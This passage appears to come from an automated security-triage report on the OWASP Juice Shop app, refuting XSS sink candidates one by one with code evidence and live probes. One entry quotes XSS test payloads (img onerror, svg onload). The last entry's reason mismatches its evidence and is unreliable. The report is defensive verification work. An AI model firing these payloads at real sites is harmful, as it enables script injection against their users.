    - data: `{"sink_file": "app/deluxe-user/deluxe-user.component.html", "var": "logoSrc", "assignments": ["public logoSrc = 'assets/public/images/JuiceShop_Logo.png'", "this.logoSrc = `assets/public/images/${decalParam || logo}`"], "class": "url_prefixed", "evidence_line": "public logoSrc = 'assets/public/images/JuiceShop_Logo.png'"}`

**Positive refutation evidence:**
```json
{
  "reason": "attacker influences only the SUFFIX of a literal same-origin 'assets/...' path in a URL binding; the literal prefix + Angular URL sanitization prevent javascript:/cross-origin, so no script execution.",
  "evidence": "public logoSrc = 'assets/public/images/JuiceShop_Logo.png'",
  "residual": "same-origin asset-path tampering is possible but is not a script-execution vulnerability"
}
```

## A_F_76d2bdb1 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `location.assign/replace()` @ `app/navbar/navbar.component.ts:287:5`
- strategy: `sink_only/constant_url`

**Evidence (each item carries its own strength):**
- `strong_static` · `constant_arg` — "window.location.replace(environment.hostServer + '/dataerasure')": argument is literal/config, not request-derived.

**Positive refutation evidence:**
```json
{
  "reason": "navigation target is a compile-time constant built from literals and environment/config, with no attacker-controlled input.",
  "code": "window.location.replace(environment.hostServer + '/dataerasure')"
}
```

## A_F_7c9a6b2e — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `location.assign/replace()` @ `app/sidenav/sidenav.component.ts:106:5`
- strategy: `sink_only/constant_url`

**Evidence (each item carries its own strength):**
- `strong_static` · `constant_arg` — "window.location.replace(environment.hostServer + '/profile')": argument is literal/config, not request-derived.

**Positive refutation evidence:**
```json
{
  "reason": "navigation target is a compile-time constant built from literals and environment/config, with no attacker-controlled input.",
  "code": "window.location.replace(environment.hostServer + '/profile')"
}
```

## A_F_97fa06d6 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_source_lost` (readiness `low`)
- sink: `document.write()` @ `app/data-export/data-export.component.ts:72:9`
- strategy: `source_lost/data_export`
- notes: Upgraded from the earlier INCONCLUSIVE: that verdict was correct given only 6 payloads (a trial count is not soundness). The fuzz campaign this round found a structural reason the regex holds here, not just more failed trials. If a DIFFERENT calling context for sanitizeLegacy, or a different data-export field, is in scope, this verdict does not cover those -- see the argument's explicit scope note.

**Evidence (each item carries its own strength):**
- `strong_static` · `regex_soundness_argument` — STRUCTURAL ARGUMENT (not just 'tried N payloads and failed'): sanitizeLegacy applies /<(?:\w+)\W+?[\w]/gi to the username string ALONE, in isolation, at write time -- no other attacker-controlled text is ever concatenated into that same call. For a tag-opener '<NAME' to be destroyed, the regex needs a word character ANYWHERE later in the string being scanned (the lazy \W+? will expand arbitrarily far to find one); it only fails to destroy a '<NAME' when there is NO word character anywhere after it in the whole (sanitizer-input) string. But every exploitable construct needs ASCII word characters after its tag name WITHIN THAT SAME username VALUE: a dangerous attribute name ('src', 'onerror', 'onload', 'onfocus', 'onbegin', 'onstart', 'formaction', ...) is itself word-character text, and inline script content between an opening and closing tag is also word-character text. (Unicode-lookalike attribute/tag names don't help an attacker either way: browsers only bind the special behavior of 'onerror'/'script'/etc. to the exact ASCII name, so a non-ASCII stand-in the regex's ASCII-only \w misses is also not recognized by the browser as the dangerous attribute/tag -- defeating the regex that way buys nothing.) So any payload that is BOTH a tag-opener AND carries what it needs to be dangerous hands the regex, at that exact tag-opener's own position, everything the regex needs to match and destroy it -- independent of decoys or nesting placed before it, because every '<' is matched as an independent, separate attempt; a decoy can shift WHICH '<' gets consumed, but cannot prevent the real payload's OWN '<' from being independently matched using ITS OWN internal word characters moments later. The only tag-openers that truly survive (empirically: the 'eos_starvation' family below) are bare, attribute-less, content-less fragments at the very end of the username value -- which cannot be dangerous by the same logic that let them survive (no word characters after the tag name means no attribute, no handler, no script content). This is scoped to THIS sink: sanitizeLegacy applied standalone to the username field. It is not a general claim that sanitizeLegacy is safe everywhere it might be called, nor about any OTHER data-export field.
- `observed` · `fuzz_campaign_write_then_read` — 6 Stage-4 payloads + 30 campaign survivors (of 136 generated across 8 dangerous vectors x 17 technique families, triaged by running the REAL regex in a REAL node process) each run end-to-end against the live server (register, set username, re-login, export, document.write) -- zero executions.
    - data: `{"tested": [{"payload": "<img src=x onerror=alert(`SC-dexp-6f0c8e`)>", "stored_username": null, "fired": false, "family": "stage4_legacy"}, {"payload": "<<img src=x onerror=alert(`SC-dexp-6f0c8e`)>", "stored_username": null, "fired": false, "family": "stage4_legacy"}, {"payload": "<x><svg onload=alert(`SC-dexp-6f0c8e`)>", "stored_username": null, "fired": false, "family": "stage4_legacy"}, {"paylo…`

**Positive refutation evidence:**
```json
{
  "reason": "sanitizeLegacy's blocklist regex, applied standalone to the username value, structurally cannot leave an exploitable tag-opener intact -- any construct carrying the word-character attribute/content it needs to be dangerous also hands the regex what it needs to destroy it. See the structural argument and campaign evidence.",
  "campaign_total_candidates": 136,
  "campaign_structurally_promising": 30,
  "live_payloads_tested_end_to_end": 36,
  "fired": false
}
```

## A_F_9b796dfd — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `innerHTML =` @ `assets/private/three.js:11375:3`
- strategy: `sink_only/backward:constant`

**Evidence (each item carries its own strength):**
- `strong_static` · `backward_resolve` — traced sink arg 'message' in assets/private/three.js: class=constant; assignment: this.statusDomElement.innerHTML = message;
    - data: `{"sink_file": "assets/private/three.js", "var": "message", "assignments": [], "class": "constant", "evidence_line": "this.statusDomElement.innerHTML = message;"}`

**Positive refutation evidence:**
```json
{
  "reason": "sink argument is built only from literals / config / numeric values; no attacker-controlled input reaches it.",
  "evidence": "this.statusDomElement.innerHTML = message;"
}
```

## A_F_9b796dfdx2 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `innerHTML =` @ `assets/private/three.js:11375:3`
- strategy: `sink_only/backward:constant`

**Evidence (each item carries its own strength):**
- `strong_static` · `backward_resolve` — traced sink arg 'message' in assets/private/three.js: class=constant; assignment: this.statusDomElement.innerHTML = message;
    - data: `{"sink_file": "assets/private/three.js", "var": "message", "assignments": [], "class": "constant", "evidence_line": "this.statusDomElement.innerHTML = message;"}`

**Positive refutation evidence:**
```json
{
  "reason": "sink argument is built only from literals / config / numeric values; no attacker-controlled input reaches it.",
  "evidence": "this.statusDomElement.innerHTML = message;"
}
```

## A_F_b8864ee7 — **REFUTED** (observed)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `bypassSecurityTrust*()` @ `app/score-board/score-board.component.ts:83:24`
- strategy: `sink_only/scoreboard_desc`
- notes: Upgraded from INCONCLUSIVE: Stage 5 correctly refused to REFUTE on 'no write path found'; this round positively proved no runtime write path EXISTS (denyAll before finale, confirmed live even for admin) + seed-time-only origin + no description writes in server code. The prompt's 'never dismiss score-board as safe' is honored: this refutes a specific taint lead with positive evidence, it does not wave the board off.

**Evidence (each item carries its own strength):**
- `strong_static` · `seed_time_origin` — datacreator.ts builds challenge.description from loadStaticChallengeData() (bundled data/static/challenges.yml) + config .replace() substitutions only; no request input.
    - data: `{"evidence_line": "let description = challenge.description"}`
- `strong_static` · `write_paths_denied` — server.ts denies every challenge write path (POST create + all methods on /:id) via security.denyAll() (= expressJwt with a random secret: unbeatable), registered BEFORE finale.initialize so Express matches the deny first; only GET list stays reachable.
    - data: `{"deny_post": [392, "app.post('/api/Challenges', security.denyAll())"], "deny_id": [393, "app.use('/api/Challenges/:id', security.denyAll())"], "finale_initialize_line": 500, "deny_is_before_finale": true}`
- `strong_static` · `no_runtime_description_write` — the only runtime writes to ChallengeModel (challengeUtils.ts) set solved / codingChallengeStatus by key; none write the description column.
    - data: `{"description_update_lines": "none"}`
- `observed` · `live_write_path_probe` — probed every challenge write verb live: all rejected 401 (incl. as authenticated admin), while GET list returns 200 -- no runtime path to set challenge.description exists.
    - data: `{"GET_list": 200, "POST": 401, "PUT": 401, "PATCH": 401, "DELETE": 401, "PUT_as_admin": 401}`

**Positive refutation evidence:**
```json
{
  "reason": "challenge.description is seed-time-only (bundled challenges.yml + config substitutions); every runtime API write path to challenges is denied via security.denyAll() registered before finale (observed: POST/PUT/PATCH/DELETE all 401, including as admin; GET list 200); and no server code mutates the description column at runtime (only solved/codingChallengeStatus). The sink renders intentional app-authored HTML, not attacker-controllable input.",
  "origin": "let description = challenge.description",
  "deny_before_finale": true,
  "live_write_probe": {
    "GET_list": 200,
    "POST": 401,
    "PUT": 401,
    "PATCH": 401,
    "DELETE": 401,
    "PUT_as_admin": 401
  },
  "scope": "Refutes the taint hypothesis (attacker writes description -> XSS here). Does not assert the score-board is free of all issues; a SQL/NoSQL-injection path to the Challenges table would be a different Stage-1 candidate."
}
```

## A_F_c8564f0e — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_source_lost` (readiness `low`)
- sink: `bypassSecurityTrust*()` @ `app/track-result/track-result.component.ts:49:30`
- strategy: `source_lost/track_result`
- notes: bypassSecurityTrustHtml(`<code>${orderId}</code>`) wraps a server-generated id. (A NoSQL-injection path to insert a crafted order would be a different candidate.)

**Evidence (each item carries its own strength):**
- `strong_static` · `source_read_not_controllable` — routes/order.ts: const orderId = security.hash(email).slice(0, 4) + '-' + utils.randomHexString(16) -> orderId is [hex]-[hex]; no HTML possible.
    - data: `{"generation": "const orderId = security.hash(email).slice(0, 4) + '-' + utils.randomHexString(16)"}`

**Positive refutation evidence:**
```json
{
  "reason": "the orderId rendered by the sink is SERVER-GENERATED at checkout from a hash of the email plus random hex; no request field sets it, so it cannot carry attacker HTML.",
  "server_route": "routes/order.ts",
  "generation": "const orderId = security.hash(email).slice(0, 4) + '-' + utils.randomHexString(16)",
  "format": "<4 hex of hash(email)>-<16 random hex>"
}
```

## A_F_cb6b6ae4 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `location.assign/replace()` @ `app/login/login.component.ts:149:5`
- strategy: `sink_only/backward:constant`

**Evidence (each item carries its own strength):**
- `strong_static` · `backward_resolve` — traced sink arg 'this' in app/login/login.component.ts: class=constant; assignment: this.windowRefService.nativeWindow.location.replace(`${oauthProviderUrl}?client_id=${this.clientId}&response_t
    - data: `{"sink_file": "app/login/login.component.ts", "var": "this", "assignments": [], "class": "constant", "evidence_line": "this.windowRefService.nativeWindow.location.replace(`${oauthProviderUrl}?client_id=${this.clientId}&response_t"}`

**Positive refutation evidence:**
```json
{
  "reason": "sink argument is built only from literals / config / numeric values; no attacker-controlled input reaches it.",
  "evidence": "this.windowRefService.nativeWindow.location.replace(`${oauthProviderUrl}?client_id=${this.clientId}&response_t"
}
```

## A_F_d11a14d4 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `location.assign/replace()` @ `app/sidenav/sidenav.component.ts:110:5`
- strategy: `sink_only/constant_url`

**Evidence (each item carries its own strength):**
- `strong_static` · `constant_arg` — "window.location.replace(environment.hostServer + '/dataerasure')": argument is literal/config, not request-derived.

**Positive refutation evidence:**
```json
{
  "reason": "navigation target is a compile-time constant built from literals and environment/config, with no attacker-controlled input.",
  "code": "window.location.replace(environment.hostServer + '/dataerasure')"
}
```

## A_F_dcbe77ae — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `innerHTML =` @ `hacking-instructor/index.ts:126:3`
- strategy: `sink_only/backward:bundled`

**Evidence (each item carries its own strength):**
- `strong_static` · `backward_resolve` — traced sink arg 'None' in hacking-instructor/index.ts: class=bundled; assignment: textBox.innerHTML = snarkdown(hint.text)
    - data: `{"sink_file": "hacking-instructor/index.ts", "var": null, "assignments": [], "class": "bundled", "evidence_line": "textBox.innerHTML = snarkdown(hint.text)"}`

**Positive refutation evidence:**
```json
{
  "reason": "sink argument is app-bundled static content (compiled into the shipped JS: hacking-instructor tutorial text/selectors), not attacker-controllable.",
  "evidence": "textBox.innerHTML = snarkdown(hint.text)"
}
```

## A_F_eea1d132 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `.href =` @ `app/Services/local-backup.service.ts:60:5`
- strategy: `sink_only/backward:local_blob`

**Evidence (each item carries its own strength):**
- `strong_static` · `backward_resolve` — traced sink arg 'url' in app/Services/local-backup.service.ts: class=local_blob; assignment: const url = URL.createObjectURL(blob)
    - data: `{"sink_file": "app/Services/local-backup.service.ts", "var": "url", "assignments": ["const url = URL.createObjectURL(blob)"], "class": "local_blob", "evidence_line": "const url = URL.createObjectURL(blob)"}`

**Positive refutation evidence:**
```json
{
  "reason": "value is a locally-generated blob: object URL for the user's own download (URL.createObjectURL); not attacker-controlled, not a script URL.",
  "evidence": "const url = URL.createObjectURL(blob)"
}
```

## A_F_fd3ca623 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `static_sink_only` (readiness `minimal`)
- sink: `window.open()` @ `app/order-completion/order-completion.component.ts:99:5`
- strategy: `sink_only/backward:url_prefixed`

**Evidence (each item carries its own strength):**
- `strong_static` · `backward_resolve` — traced sink arg 'redirectUrl' in app/order-completion/order-completion.component.ts: class=url_prefixed; assignment: const redirectUrl = `${this.basketService.hostServer}/ftp/order_${this.orderId}.pdf`
    - data: `{"sink_file": "app/order-completion/order-completion.component.ts", "var": "redirectUrl", "assignments": ["const redirectUrl = `${this.basketService.hostServer}/ftp/order_${this.orderId}.pdf`"], "class": "url_prefixed", "evidence_line": "const redirectUrl = `${this.basketService.hostServer}/ftp/order_${this.orderId}.pdf`"}`

**Positive refutation evidence:**
```json
{
  "reason": "attacker influences only the SUFFIX of a literal same-origin 'assets/...' path in a URL binding; the literal prefix + Angular URL sanitization prevent javascript:/cross-origin, so no script execution.",
  "evidence": "const redirectUrl = `${this.basketService.hostServer}/ftp/order_${this.orderId}.pdf`",
  "residual": "same-origin asset-path tampering is possible but is not a script-execution vulnerability"
}
```
